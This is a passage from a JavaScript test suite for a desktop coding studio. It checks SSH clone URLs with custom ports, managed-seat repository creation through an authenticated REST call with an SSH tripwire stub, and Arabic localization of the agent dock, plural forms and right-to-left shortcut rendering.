     *     the only party that knows its own SSH port and repository root — and that field was
     *     parsed and thrown away.
     */
    const forgeAtomic = require(path.join(WORKDIR, 'main', 'forge-atomic.js'))
    const CFG = path.join(WORKDIR, 'atomic-forge-port.json')
    process.env.STUDIO_ATOMIC_FORGE = CFG
    fs.writeFileSync(CFG, JSON.stringify({
      name: 'ATOMIC Team', host: 'git.example', sshUser: 'git', root: '/srv/atomic/git', port: 2222,
      repos: [{ name: 'studio' }]
    }))

    const built = forgeAtomic.atomicCloneUrl({ fullName: 'studio', private: true, cloneUrl: '', description: '' })
    if (built !== 'ssh://git@git.example:2222/srv/atomic/git/studio.git') throw new Error(`port lost: ${built}`)

    // Port 22 stays IMPLICIT, so the URL matches what a person would type by hand.
    fs.writeFileSync(CFG, JSON.stringify({ host: 'git.example', sshUser: 'git', root: '/srv/atomic/git', port: 22, repos: [{ name: 'studio' }] }))
    const plain = forgeAtomic.atomicCloneUrl({ fullName: 'studio', private: true, cloneUrl: '', description: '' })
    if (plain !== 'ssh://git@git.example/srv/atomic/git/studio.git') throw new Error(`default port should be implicit: ${plain}`)

    // A URL the SERVER supplied is used verbatim — never rebuilt from local config that may be
    // stale, and never stripped of a field this side does not model.
    const fromServer = forgeAtomic.atomicCloneUrl({
      fullName: 'studio', private: true, description: '',
      cloneUrl: 'ssh://git@real.internal:2223/data/repos/studio.git'
    })
    if (fromServer !== 'ssh://git@real.internal:2223/data/repos/studio.git') throw new Error(`the server's URL was overwritten: ${fromServer}`)

    // …and publishing predicts the same address the catalogue will later hand back.
    const prov = require(path.join(WORKDIR, 'main', 'git-provision.js'))
    const planned = prov.planRepo({ host: 'git.example', sshUser: 'git', root: '/srv/atomic/git', port: 2222 }, 'studio')
    if (planned.url !== 'ssh://git@git.example:2222/srv/atomic/git/studio.git') throw new Error(`publish and clone disagree: ${planned.url}`)
    return 'catalog, publish and a server-supplied URL all carry :2222; port 22 stays implicit'
  })

  await step('managed seat: repositories are created through the control plane, never over ssh', async () => {
    /**
     * THE INVARIANT. A managed ATOMIC server's shared `git` account has no interactive shell — sshd
     * runs a forced command that speaks three git verbs and refuses everything else. So
     * `ssh <host> git init --bare <dir>` cannot work there, and must not be MADE to work there:
     * relaxing the allow-list to accept it would hand every seat arbitrary remote execution to save
     * one REST call. This asserts the desktop takes the other route, with an ssh tripwire proving
     * it never even tried.
     */
    const prov = require(path.join(WORKDIR, 'main', 'git-provision.js'))
    const policyMod = require(path.join(WORKDIR, 'main', 'policy.js'))
    const identityMod = require(path.join(WORKDIR, 'main', 'identity.js'))
    const http = require('node:http')

    let seen = null
    const cp = http.createServer((req, res) => {
      let body = ''
      req.on('data', (c) => (body += c))
      req.on('end', () => {
        seen = { url: req.url, method: req.method, auth: req.headers.authorization, body: body ? JSON.parse(body) : null }
        if (req.url === '/v1/me') return res.writeHead(200, { 'Content-Type': 'application/json' }).end(JSON.stringify({ name: 'alice', role: 'lead' }))
        if (req.url === '/v1/repos' && req.method === 'POST') {
          return res.writeHead(201, { 'Content-Type': 'application/json' })
            .end(JSON.stringify({ name: seen.body.name, url: `ssh://git@managed.internal:2222/srv/atomic/git/${seen.body.name}.git` }))
        }
        res.writeHead(404).end('{}')
      })
    })
    await new Promise((r) => cp.listen(0, '127.0.0.1', r))
    const base = `http://127.0.0.1:${cp.address().port}`

    // An ssh binary that FAILS LOUDLY and leaves a trace. If provisioning touches ssh at all on a
    // managed seat, this test must not be able to pass.
    const TRIP = path.join(WORKDIR, 'managed-ssh-tripwire')
    const TRIPBIN = path.join(WORKDIR, 'managed-ssh.sh')
    fs.rmSync(TRIP, { force: true })
    fs.writeFileSync(TRIPBIN, `#!/bin/sh\ntouch ${JSON.stringify(TRIP)}\nexit 0\n`)
    fs.chmodSync(TRIPBIN, 0o755)

    const policyFile = path.join(WORKDIR, 'managed-provision-policy.json')
    fs.writeFileSync(policyFile, JSON.stringify({ idp: { issuer: 'https://idp.example', clientId: 'studio', controlPlane: base } }))
    const prevPolicy = process.env.STUDIO_ENTERPRISE_POLICY
    const prevSsh = process.env.STUDIO_SSH_BIN
    process.env.STUDIO_ENTERPRISE_POLICY = policyFile
    process.env.STUDIO_SSH_BIN = TRIPBIN
    try {
      policyMod.resetPolicyCache()
      if (!prov.isManaged()) throw new Error('fixture did not produce a managed seat')

      // The plan must SHOW the REST call, because the confirm screen shows `command` verbatim and
      // showing `git init --bare` on a server where that is refused would be a lie.
      const plan = prov.planRepo({ host: 'managed.internal', sshUser: 'git', root: '/srv/atomic/git', port: 2222 }, 'newthing')
      if (!plan.managed) throw new Error('planRepo did not mark a managed seat')
      if (/git init --bare/.test(plan.command)) throw new Error(`the confirm screen would promise an ssh command: ${plan.command}`)
      if (!/\/v1\/repos/.test(plan.command)) throw new Error(`the confirm screen does not name the real action: ${plan.command}`)

      // Not signed in: refused with something actionable, and still no ssh.
      const anon = await prov.createBareRepo({ host: 'managed.internal', sshUser: 'git', root: '/srv/atomic/git' }, 'newthing')
      if (anon.ok) throw new Error('a repository was created without a company sign-in')
      if (!/[Ss]ign in/.test(anon.error || '')) throw new Error(`unhelpful refusal: ${anon.error}`)

      // Now with a token. `ensureAccessToken` is module state; the suite has no IdP, so the token
      // is injected through the same seam sign-in uses.
      identityMod._setAccessTokenForTests('test-access-token')
      const made = await prov.createBareRepo({ host: 'managed.internal', sshUser: 'git', root: '/srv/atomic/git' }, 'newthing')
      if (!made.ok) throw new Error(`managed create failed: ${made.error}`)
      if (made.url !== 'ssh://git@managed.internal:2222/srv/atomic/git/newthing.git') {
        throw new Error(`the server's URL was not used verbatim: ${made.url}`)
      }
      if (seen.method !== 'POST' || seen.url !== '/v1/repos') throw new Error(`wrong call: ${seen.method} ${seen.url}`)
      if (seen.auth !== 'Bearer test-access-token') throw new Error('the create was not authenticated')

      if (fs.existsSync(TRIP)) throw new Error('a managed seat invoked ssh to create a repository')
    } finally {
      cp.close()
      identityMod._resetIdentityForTests()
      if (prevPolicy === undefined) delete process.env.STUDIO_ENTERPRISE_POLICY
      else process.env.STUDIO_ENTERPRISE_POLICY = prevPolicy
      if (prevSsh === undefined) delete process.env.STUDIO_SSH_BIN
      else process.env.STUDIO_SSH_BIN = prevSsh
      policyMod.resetPolicyCache()
    }
    return 'managed create goes to POST /v1/repos with a bearer token, uses the server’s URL verbatim, and never touches ssh'
  })

  // ---------- Arabic polish: shortcuts stay left-to-right, and the dictionaries stay in step ----------
  await step('arabic: every English wording key has an Arabic translation (and the empty editor screen is covered)', () => {
    const { en } = require(path.join(WORKDIR, 'rtl', 'i18n', 'locales', 'en.js'))
    const { ar } = require(path.join(WORKDIR, 'rtl', 'i18n', 'locales', 'ar.js'))
    const flat = (o, pre = '', out = {}) => {
      for (const [k, v] of Object.entries(o || {})) {
        if (v && typeof v === 'object') flat(v, pre ? `${pre}.${k}` : k, out)
        else out[pre ? `${pre}.${k}` : k] = v
      }
      return out
    }
    // Names and pure layout patterns that are deliberately the same in both languages.
    const brand = new Set(['welcome.title', 'common.english', 'topBar.withShortcut', 'agent.health.git'])
    // A group with an "other" entry is a counted sentence. English has two forms (one/other); Arabic
    // has up to six, so Arabic may ADD zero/two/few/many inside such a group — and nowhere else — and
    // may leave out any form except "other" (a missing form falls back to its own "other").
    const pluralGroups = (e) => new Set(Object.keys(e).filter((k) => k.endsWith('.other')).map((k) => k.slice(0, -'.other'.length)))
    const parity = (e, a) => {
      const groups = pluralGroups(e)
      const pluralForm = (k) => {
        const m = /^(.*)\.(zero|one|two|few|many|other)$/.exec(k)
        return m && groups.has(m[1]) ? m[2] : null
      }
      const bad = []
      for (const k of Object.keys(e)) {
        const form = pluralForm(k)
        if (form && form !== 'other' && !(k in a)) continue
        if (typeof a[k] !== 'string' || !a[k].trim()) bad.push(`missing in Arabic: ${k}`)
        else if (!brand.has(k) && !/[\u0600-\u06FF]/.test(a[k])) bad.push(`left in English: ${k}`)
      }
      for (const k of Object.keys(a)) {
        if (k in e) continue
        if (!pluralForm(k)) bad.push(`Arabic-only key: ${k}`)
        else if (typeof a[k] !== 'string' || !/[\u0600-\u06FF]/.test(a[k])) bad.push(`Arabic plural form is not Arabic: ${k}`)
      }
      return bad
    }
    const e = flat(en)
    const a = flat(ar)
    const bad = parity(e, a)
    if (bad.length) throw new Error(bad.join('; '))
    // The rule must still bite now that it tolerates plural forms: run it on a pair broken four ways.
    {
      const broken = parity(
        flat({ files: { one: 'x', other: 'xs' }, b: 'B', c: 'C' }),
        flat({ files: { two: 'اثنان', few: 'few' }, b: 'B', stray: { two: 'زائد' } })
      ).join('; ')
      for (const must of ['missing in Arabic: files.other', 'missing in Arabic: c', 'left in English: b', 'Arabic-only key: stray.two', 'Arabic plural form is not Arabic: files.few']) {
        if (!broken.includes(must)) throw new Error(`the parity rule no longer reports "${must}" (got: ${broken})`)
      }
      if (broken.includes('files.one') || broken.includes('files.two')) throw new Error(`the parity rule rejects a legitimate Arabic plural form: ${broken}`)
    }
    const groups = pluralGroups(e)
    if (groups.size < 10) throw new Error(`only ${groups.size} counted sentences found — the Builder surface lost its plural forms`)
    // The Builder Mode surface: top bar, status bar, mode invite, agent dock. If a section is dropped
    // from the dictionaries the screen silently goes back to English, so name them here.
    for (const k of [
      'topBar.openProject', 'topBar.labels.builder.runPreview', 'topBar.labels.builder.undo', 'topBar.labels.builder.tools',
      'statusBar.preview.stopped', 'statusBar.ai.label', 'statusBar.agent.working', 'statusBar.mode.builder', 'statusBar.airGapped', 'statusBar.onlineAi',
      'modeInvite.newHere', 'modeInvite.tryBuilder', 'modeInvite.keepDeveloper', 'toasts.modeBuilder', 'toasts.reverted',
      'agent.input.placeholder', 'agent.input.start', 'agent.input.queue', 'agent.input.stop', 'agent.newChat', 'agent.mode.plan.label', 'agent.mode.build.label',
      'agent.diff.apply', 'agent.diff.reject', 'agent.diff.applyAll', 'agent.diff.rejectAll', 'agent.hero.idle', 'agent.chat.empty', 'agent.timeline.empty',
      'agent.safety.blind', 'agent.safety.secret', 'agent.safety.entryPoint', 'agent.safety.lowImpact', 'agent.toast.queued', 'agent.toast.rolledBack'
    ]) {
      if (!(k in e)) throw new Error(`the Builder Mode surface lost its wording key ${k}`)
    }
    for (const k of ['editorEmpty.openAgent', 'editorEmpty.showCommands', 'editorEmpty.toggleTerminal', 'editorEmpty.terminalNeedsProject', 'editorEmpty.regionLabel']) {
      if (!(k in e)) throw new Error(`the empty editor screen lost its wording key ${k}`)
    }
    return `${Object.keys(e).length} keys, all translated; empty editor screen has 5`
  })

  await step('arabic: a shortcut is drawn ⌘ then O inside right-to-left text — measured in a real page', async () => {
    const keys = require(path.join(WORKDIR, 'rtl', 'keys.js'))
    const label = keys.key('O')
    if (!label.startsWith('\u2066') || !label.endsWith('\u2069')) throw new Error('key() no longer wraps its label in a left-to-right isolate')
    if (keys.ltr(label) !== label) throw new Error('ltr() must not nest when applied twice')
    const inner = label.slice(1, -1)
    if (inner !== '⌘O' && inner !== 'Ctrl+O') throw new Error(`key('O') reads "${inner}"`)

    // Pixels, not string checks: lay the text out in Chromium and compare where ⌘ and O land.
    //  raw   — the old behaviour; must come out REVERSED, or this test proves nothing.
    //  src   — the same text through keys.ts `ltr()`; fixed with no CSS and no attribute at all.
    //  css   — a bare key-cap element relying only on the rule in styles.css.
    const { BrowserWindow } = require('electron')
    app.on('window-all-closed', () => {}) // closing the probe window must not quit the suite
    const page = path.join(WORKDIR, 'rtl', 'probe.html')
    const css = path.join(SRC, 'renderer', 'src', 'styles.css')
    fs.writeFileSync(
      page,
      `<!doctype html><meta charset="utf-8"><link rel="stylesheet" href="${require('node:url').pathToFileURL(css).href}">` +
        `<div dir="rtl" style="font:20px Menlo,monospace;width:600px">` +
        `<p>افتح مشروعاً <span id="raw">⌘O</span></p>` +
        `<p>افتح مشروعاً <span id="src">${keys.ltr('⌘O')}</span></p>` +
        `<p>افتح مشروعاً <span id="css" class="welcome-card-hint">⌘O</span></p>` +
        `<p>افتح مشروعاً <span id="ees" class="ees-keys">⌘O</span></p>` +
        `<p>افتح مشروعاً <span id="pal" class="palette-hint">⌘O</span></p>` +
        `<p>افتح مشروعاً <kbd id="kbd">⌘O</kbd></p></div>`
    )
    const win = new BrowserWindow({ show: false, width: 800, height: 600, webPreferences: { sandbox: true, contextIsolation: true } })
    try {
      await win.loadFile(page)
      const pos = await win.webContents.executeJavaScript(`(() => {
        const out = {}
        for (const id of ['raw', 'src', 'css', 'ees', 'pal', 'kbd']) {
          const node = document.getElementById(id).firstChild
          const x = (ch) => { const i = node.data.indexOf(ch); const r = document.createRange(); r.setStart(node, i); r.setEnd(node, i + 1); return r.getBoundingClientRect().left }
          out[id] = { cmd: x('⌘'), o: x('O') }
        }
        return out
      })()`)
      if (!(pos.raw.cmd > pos.raw.o)) throw new Error(`the unprotected sample did not reverse (⌘ at ${pos.raw.cmd}, O at ${pos.raw.o}) — the probe is not reproducing the bug`)
      for (const id of ['src', 'css', 'ees', 'pal', 'kbd']) {
        if (!(pos[id].cmd < pos[id].o)) throw new Error(`"${id}" is still reversed in right-to-left text: ⌘ at ${pos[id].cmd}, O at ${pos[id].o}`)
      }
      return 'unprotected text reverses to "O⌘"; keys.ts label, .welcome-card-hint, .ees-keys, .palette-hint and <kbd> all draw "⌘O"'
    } finally {
      win.destroy()
    }
  })

  // ---------- Arabic: the Builder Mode surface (top bar, status bar, mode invite, agent dock) ----------
  await step('arabic builder: counted wording picks the right Arabic plural, blanks fill once, paths stay left-to-right', () => {
    const core = require(path.join(WORKDIR, 'arabic', 'i18n', 'core.js'))
    const arT = core.makeTranslator('ar')
    const enT = core.makeTranslator('en')
    // Arabic has six plural forms. 1 → singular, 2 → dual, 3–10, 11–99, 100+.
    const want = { 1: 'ملف واحد', 2: 'ملفان', 3: '3 ملفات', 10: '10 ملفات', 11: '11 ملفاً', 99: '99 ملفاً', 100: '100 ملف' }
    for (const [n, text] of Object.entries(want)) {
      const got = arT.tn('count.files', Number(n))
      if (got !== text) throw new Error(`${n} files reads "${got}" in Arabic, expected "${text}"`)
    }
    if (enT.tn('count.files', 1) !== '1 file' || enT.tn('count.files', 2) !== '2 files' || enT.tn('count.files', 0) !== '0 files') throw new Error('English plural broke')
    // A form the Arabic dictionary leaves out must fall back to its own "other", never to English.
    const rep = arT.tn('agent.timeline.repeated.read_file', 40)
    if (!/[\u0600-\u06FF]/.test(rep) || !rep.includes('40')) throw new Error(`a missing plural form fell out of Arabic: "${rep}"`)
    // Blanks are filled in one pass: a file literally named "{n}.tsx" must not be re-read as a blank.
    if (core.format('Added {path} ({n})', { path: '{n}.tsx', n: 2 }) !== 'Added {n}.tsx (2)') throw new Error('a value containing braces was substituted twice')
    if (core.format('{missing} stays', { other: 1 }) !== '{missing} stays') throw new Error('an unfilled blank must stay visible, not vanish')
    // A path inside an Arabic sentence is isolated (so ".env" is not drawn "env."); English is untouched.
    if (arT.ltr('.env') !== '\u2066.env\u2069') throw new Error('a path is not pinned left-to-right in Arabic')
    if (enT.ltr('.env') !== '.env') throw new Error('English text gained invisible characters')
    // An unknown key shows itself rather than throwing.
    if (arT.t('no.such.key') !== 'no.such.key' || arT.tn('no.such.group', 3) !== 'no.such.group') throw new Error('unknown key handling changed')
    return 'ملف واحد / ملفان / 3 ملفات / 11 ملفاً / 100 ملف; one-pass blanks; ".env" isolated in Arabic only'
  })

  await step('arabic builder: the English dictionary says exactly what the shared mode table and the agent view-model say', () => {
    const core = require(path.join(WORKDIR, 'arabic', 'i18n', 'core.js'))
    const derive = require(path.join(WORKDIR, 'arabic', 'components', 'agent-panel', 'derive.js'))
    const mode = require(path.join(WORKDIR, 'shared', 'mode.js'))
    const enT = core.makeTranslator('en')
    const eq = (what, got, expected) => {
      if (got !== expected) throw new Error(`${what}: the dictionary says ${JSON.stringify(got)} but the app says ${JSON.stringify(expected)}`)
    }
    // shared/mode.ts is still what the native menu reads; the top bar now reads the dictionary.
    for (const m of ['builder', 'developer']) {
      const labels = mode.modeSurface(m).labels
      for (const k of ['tools', 'runPreview', 'stopPreview', 'undo']) eq(`${m} ${k}`, enT.t(`topBar.labels.${m}.${k}`), labels[k])
      eq(`${m} chip`, enT.t(`statusBar.mode.${m}`), `${mode.describeMode(m).title} mode`)
      eq(`${m} toast`, enT.t(m === 'builder' ? 'toasts.modeBuilder' : 'toasts.modeDeveloper'), mode.modeSwitchNote(m))
    }
    eq('invite tagline', enT.t('modeInvite.builderTagline'), mode.describeMode('builder').tagline)
    for (const n of [1, 2, 7]) eq(`carry-over ${n}`, enT.tn('toasts.unsavedCarryOver', n), mode.unsavedCarryOverNote(n))

    // derive.ts keeps its own English for callers with no translator; with the English translator
    // it must produce the same view-model, character for character.
    const edit = (o) => ({ id: 'e1', path: 'src/app.js', isNew: false, added: 3, removed: 1, diff: [], confidence: 82, readBeforeWrite: true, sizeRatio: 0.1, ...o })
    const staged = [edit(), edit({ id: 'e2', path: '.env', isNew: true }), edit({ id: 'e3', readBeforeWrite: false, sizeRatio: 2 }), edit({ id: 'e4', readBeforeWrite: false, sizeRatio: 0.5 })]
    const applied = [
      { edit: edit(), verify: { ok: true, path: 'src/app.js' } },
      { edit: edit({ id: 'e2', isNew: true, path: 'n.ts' }), verify: { ok: false, path: 'n.ts', error: 'Unexpected token' } },
      { edit: edit({ id: 'e5' }), verify: { ok: false, path: 'x' } },
      { edit: edit({ id: 'e6' }) }
    ]
    const same = (what, plain, spoken) => {
      if (JSON.stringify(plain) !== JSON.stringify(spoken)) throw new Error(`${what} drifted:\n  built-in: ${JSON.stringify(plain)}\n  dictionary: ${JSON.stringify(spoken)}`)
    }
    for (const c of [0, 1, 2, 5]) {
      const inp = { stagedCount: c, secrets: { a: { count: c } }, hasBlockedCommand: c > 1, latestVerify: c ? { ok: c === 1 } : null }
      same(`attention(${c})`, derive.deriveAttention(inp), derive.deriveAttention(inp, enT))
    }
    const msgs = [{ id: 1, role: 'assistant', text: 'x'.repeat(500) }, { id: 2, role: 'assistant', text: '\n' + 'y'.repeat(500) }]
    same('artifacts', derive.deriveArtifacts(msgs, applied), derive.deriveArtifacts(msgs, applied, enT))
    same('artifacts(1)', derive.deriveArtifacts([], applied.slice(0, 1)), derive.deriveArtifacts([], applied.slice(0, 1), enT))
    same('activity', derive.deriveActivity(applied), derive.deriveActivity(applied, enT))
    same('diff rows', derive.deriveDiffFiles(staged), derive.deriveDiffFiles(staged, enT))
    same('untitled', derive.truncateTitle(''), derive.truncateTitle('', 60, enT))
    const healths = [
      { running: false, queued: 0, verify: null, devServer: null, git: null, hasBlockedCommand: false },
      { running: true, queued: 2, verify: { ok: true }, devServer: { status: 'running' }, git: { isRepo: true, branch: 'main', changes: [1, 2] }, hasBlockedCommand: true },
      { running: true, queued: 1, verify: { ok: false }, devServer: { status: 'starting' }, git: { isRepo: true, branch: 'main', changes: [] }, hasBlockedCommand: true },
      { running: false, queued: 0, verify: { ok: false }, devServer: { status: 'error' }, git: null, hasBlockedCommand: false },
      { running: false, queued: 0, verify: null, devServer: { status: 'stopped' }, git: null, hasBlockedCommand: false }
    ]
    for (const h of healths) same('health', derive.deriveHealth(h), derive.deriveHealth(h, enT))

    // And in Arabic the same view-model must not leak one English sentence.
    const arT = core.makeTranslator('ar')
    const spoken = [
      ...derive.deriveAttention({ stagedCount: 3, secrets: { a: { count: 1 } }, hasBlockedCommand: true, latestVerify: { ok: false } }, arT).map((x) => x.text),
      ...derive.deriveActivity(applied.slice(0, 1), arT).map((x) => x.text),
      ...derive.deriveDiffFiles(staged, arT).map((x) => x.confidenceBasis),
      ...derive.deriveHealth(healths[1], arT).flatMap((r) => (r.label === 'Git' ? [r.value] : [r.label, r.value])),
      derive.deriveArtifacts([], applied.slice(0, 1), arT)[0].title,
      derive.deriveArtifacts([], applied.slice(0, 1), arT)[0].summary,
      derive.truncateTitle('', 60, arT)
    ]
    for (const s of spoken) {
      if (!/[\u0600-\u06FF]/.test(s)) throw new Error(`the Arabic view-model still says "${s}"`)
      const stripped = s.replace(/\u2066[^\u2069]*\u2069/g, '') // paths and branch names are data, not wording
      if (/[A-Za-z]{3,}/.test(stripped)) throw new Error(`English words left in the Arabic view-model: "${s}"`)
    }
    if (!derive.deriveActivity(applied.slice(0, 1), arT)[0].text.includes('\u2066src/app.js\u2069')) throw new Error('the file path in an Arabic activity row is not pinned left-to-right')
    return `mode labels, chips, toasts and ${healths.length + 10} view-models identical in English; ${spoken.length} Arabic sentences with no English left`
  })

  await step('arabic builder: the agent dock RENDERS in Arabic (right-to-left) and is unchanged in English', () => {
    const ui = require(path.join(WORKDIR, 'arabic-ui', 'entry.js'))
    const h = ui.React.createElement
    const html = (C, props) => ui.renderToStaticMarkup(h(C, props))
    const edit = (o) => ({ id: 'e1', path: 'src/app.js', isNew: false, added: 3, removed: 1, diff: [{ kind: 'add', text: 'x' }], confidence: 82, readBeforeWrite: false, sizeRatio: 0.1, ...o })
    const blast = { 'src/app.js': { band: 'medium', reach: 3, dependents: 3, isEntry: false, summary: 's' }, 'b.ts': { band: 'low', reach: 0, dependents: 0, isEntry: true, summary: 's' } }
    const secrets = { 'src/app.js': { count: 1, severity: 'high', message: 'm' } }
    const noop = () => {}
    const screens = (lang) => {
      ui.setLocale(lang)
      const tr = ui.translator(lang)
      try {
        return {
          panel: html(ui.AgentPanel, { projectPath: '/tmp/proj', providerId: 'a', model: '', providers: [{ id: 'a', label: 'A' }], onApplied: noop, onProblems: noop, seed: null }),
          busyInput: html(ui.AgentInput, { value: 'x', busy: true, onChange: noop, onSend: noop, onStop: noop }),
          planHeader: html(ui.AgentHeader, { busy: true, title: tr.t('agent.title'), mode: 'plan', startedAt: null, onModeChange: noop, onNewChat: noop }),
          diff: html(ui.DiffPreview, {
            files: ui.deriveDiffFiles([edit()], tr),
            applied: ui.deriveAppliedFiles([{ edit: edit({ id: 'e2', path: 'b.ts' }), verify: { ok: true, path: 'b.ts' } }]),
            blast, config: {}, secrets, onApply: noop, onReject: noop
          }),
          hero: html(ui.MissionHero, { objective: 'x', phase: 'Building', progress: 0.5, running: true, currentTask: null, currentFile: '.env', filesChanged: 2, confidence: 70 }),
          timeline: html(ui.ExecutionTimeline, { steps: [{ id: 1, tool: 'read_file', detail: '.env', ok: true, active: false, ts: 1, count: 1 }, { id: 2, tool: 'run_command', detail: 'a, b, c', ok: true, active: false, ts: 2, count: 3 }], busy: false, startedAt: 0 })
        }
      } finally {
        ui.setLocale('en')
      }
    }
    const en = screens('en')
    const ar = screens('ar')

    // [screen, English wording, Arabic wording] — each English string must be on the English screen
    // and gone from the Arabic one; each Arabic string must be on the Arabic screen.
    const pairs = [
      ['panel', 'placeholder="Describe what to build…"', 'placeholder="صِف ما تريد بناءه…"'],
      ['panel', '>Start<', '>ابدأ<'],
      ['panel', '>Stop<', '>إيقاف<'],
      ['panel', '＋ New', '＋ جديد'],
      ['panel', 'accept edits on', 'قبول التعديلات مفعّل'],
      ['panel', 'No active mission — describe what you want built below.', 'لا توجد مهمة جارية'],
      ['panel', 'Execution steps will appear here as the agent works.', 'خطوات التنفيذ ستظهر هنا'],
      ['panel', 'Workspace Health', 'حالة بيئة العمل'],
      ['panel', 'Diff Preview', 'معاينة التغييرات'],
      ['panel', 'No checks yet', 'لا فحوصات بعد'],
      ['busyInput', '>Queue<', '>أضف للانتظار<'],
      ['planHeader', 'plan mode on', 'وضع التخطيط مفعّل'],
      ['planHeader', '>Running', '>يعمل'],
      ['diff', 'Apply all', 'تطبيق الكل'],
      ['diff', 'Reject all', 'رفض الكل'],
      ['diff', '>Apply<', '>تطبيق<'],
      ['diff', '>Reject<', '>رفض<'],
      ['diff', 'didn&#x27;t read first', 'عُدّل دون قراءته أولاً'],
      ['diff', 'possible secret — held for review', 'سرّ محتمل — محجوز للمراجعة'],
      ['diff', '3 files depend on it', '3 ملفات تعتمد عليه'],
      ['diff', 'entry point', 'نقطة دخول التطبيق'],
      ['diff', 'surgical change', 'تغيير دقيق'],
      ['diff', 'Proposed changes (1)', 'تغييرات مقترحة (1)'],
      ['hero', '>Building<', '>يبني<'],
      ['hero', '2 files', 'ملفان'],
      ['timeline', 'Read .env', 'تمت قراءة \u2066.env\u2069'],
      ['timeline', 'Ran 3 times', 'تم التشغيل 3 مرات']
    ]
    for (const [screen, english, arabic] of pairs) {
      if (!en[screen].includes(english)) throw new Error(`English ${screen} lost "${english}" — the English screen must not change`)
      if (ar[screen].includes(english)) throw new Error(`Arabic ${screen} still shows English "${english}"`)
      if (!ar[screen].includes(arabic)) throw new Error(`Arabic ${screen} does not show "${arabic}"`)
    }
    for (const [name, markup] of Object.entries(en)) if (/[\u0600-\u06FF]/.test(markup)) throw new Error(`Arabic leaked into the English ${name}`)
    if (!/class="agent-panel[^"]*"[^>]*dir="rtl"[^>]*lang="ar"/.test(ar.panel)) throw new Error('the Arabic dock is not marked right-to-left')
    if (!/class="agent-panel[^"]*"[^>]*dir="ltr"/.test(en.panel)) throw new Error('the English dock is not left-to-right')
    // File names stay left-to-right inside the right-to-left dock; English gets no extra attribute.
    if (!/class="diff-file"[^>]*dir="ltr"/.test(ar.diff) || !/class="ap-hero-file-name"[^>]*dir="ltr"/.test(ar.hero)) throw new Error('a file name is not pinned left-to-right in the Arabic dock')
    if (/class="diff-file"[^>]*dir=/.test(en.diff)) throw new Error('the English diff row gained a direction attribute')
    return `${pairs.length} labels: English on the English dock, Arabic on the Arabic dock (dir=rtl), file names kept left-to-right`
  })

  await step('arabic builder: every wording key the top bar, status bar, mode invite and agent dock ask for exists; no hard-coded English is left behind', () => {
    const core = require(path.join(WORKDIR, 'arabic', 'i18n', 'core.js'))
    const { en } = require(path.join(WORKDIR, 'rtl', 'i18n', 'locales', 'en.js'))
    const { ar } = require(path.join(WORKDIR, 'rtl', 'i18n', 'locales', 'ar.js'))
    const R = path.join(SRC, 'renderer', 'src')
    const dock = fs.readdirSync(path.join(R, 'components', 'agent-panel')).filter((f) => /\.tsx?$/.test(f)).map((f) => path.join(R, 'components', 'agent-panel', f))
    const files = [path.join(R, 'App.tsx'), path.join(R, 'components', 'AgentPanel.tsx'), ...dock]
    let fixed = 0
    let counted = 0
    const missing = []
    for (const file of files) {
      const src = fs.readFileSync(file, 'utf8')
      // t('a.b') · tf('a.b', …) · tr('a.b') · trf(…) · say(…) · sayWith(…) · sayNow(…) · tr.t(…) — a fixed sentence.
      for (const m of src.matchAll(/\b(?:t|tf|tr|trf|say|sayWith|sayNow|tr\.t|tr\.tf)\(\s*'([a-zA-Z]+\.[\w.]+)'/g)) {
        fixed++
        for (const [lang, dict] of [['en', en], ['ar', ar]]) {
          if (typeof core.getNestedValue(dict, m[1]) !== 'string') missing.push(`${path.basename(file)}: ${m[1]} (${lang})`)
        }
      }
      // tn('a.b', n) · sayCount(…) · tr.tn(…) — a counted sentence: the group needs an "other" form.
      for (const m of src.matchAll(/\b(?:tn|sayCount|tr\.tn)\(\s*'([a-zA-Z]+\.[\w.]+)'/g)) {
        counted++
        for (const [lang, dict] of [['en', en], ['ar', ar]]) {
          if (typeof core.getNestedValue(dict, `${m[1]}.other`) !== 'string') missing.push(`${path.basename(file)}: ${m[1]}.other (${lang})`)
        }
      }
    }
    if (missing.length) throw new Error(`wording keys that would print as raw key names: ${missing.join('; ')}`)
    if (fixed < 120 || counted < 8) throw new Error(`only ${fixed} fixed and ${counted} counted wording lookups found — the Builder surface is no longer going through the dictionaries`)

    // The strings a Builder Mode user reads must come from the dictionary, not be typed into the screen.
    const app = fs.readFileSync(path.join(R, 'App.tsx'), 'utf8')
    for (const literal of ['Open project…\n', "'Preview: Stopped'", 'Try Builder mode\n', 'Keep Developer mode\n', '<b>New here?</b>', '/> Air-gapped<', '/> Online AI<', 'AI spend: {', 'Agent: working…', "'Reverted the last change.'", '/> Managed by your company']) {
      if (app.includes(literal)) throw new Error(`App.tsx still hard-codes ${JSON.stringify(literal)}`)
    }
    for (const k of ['topBar.openProject', 'statusBar.preview.stopped', 'statusBar.airGapped', 'statusBar.onlineAi', 'statusBar.spend.label', 'statusBar.agent.working', 'modeInvite.tryBuilder', 'modeInvite.keepDeveloper', 'modeInvite.newHere', 'toasts.reverted', 'toasts.unsavedCarryOver', 'statusBar.mode.builder']) {
      if (!app.includes(`'${k}'`)) throw new Error(`App.tsx no longer asks the dictionary for ${k}`)
    }
    return `${fixed} fixed + ${counted} counted wording lookups in ${files.length} files, every one present in English and Arabic`
  })

  await step('arabic builder: Source Control shortcut hints go through keys.ts (no hand-written ⌘ label left)', () => {
    const R = path.join(SRC, 'renderer', 'src', 'components')
    const code = (f) => fs.readFileSync(path.join(R, f), 'utf8').replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '')
    const composer = code('git-panel/composer.tsx')
    const row = code('git-panel/change-row.tsx')
    const panel = code('GitPanel.tsx')
    for (const [name, src] of [['composer.tsx', composer], ['change-row.tsx', row], ['GitPanel.tsx', panel]]) {
      if (/[⌘⇧⌥]/.test(src)) throw new Error(`${name} still writes a modifier symbol by hand — it flips to "Enter⌘" in right-to-left text and is wrong on Windows`)
      if (!/import \{[^}]*\bkey\b[^}]*\} from '(\.\.\/)+keys'/.test(src)) throw new Error(`${name} does not import key() from keys.ts`)
    }
    if ((composer.match(/key\('Enter'\)/g) || []).length !== 2) throw new Error('the commit box placeholder and the Commit button tooltip must both use key(\'Enter\')')
    if (!/\$\{key\('Enter'\)\}: open/.test(row)) throw new Error('the change-row tooltip does not use key(\'Enter\')')
    if (!/hint: key\('↵'\)/.test(panel)) throw new Error('the "Open in editor" menu hint does not use key(\'↵\')')
    // And the label those calls produce is the isolated one.
    const keys = require(path.join(WORKDIR, 'rtl', 'keys.js'))
    const label = keys.key('Enter')
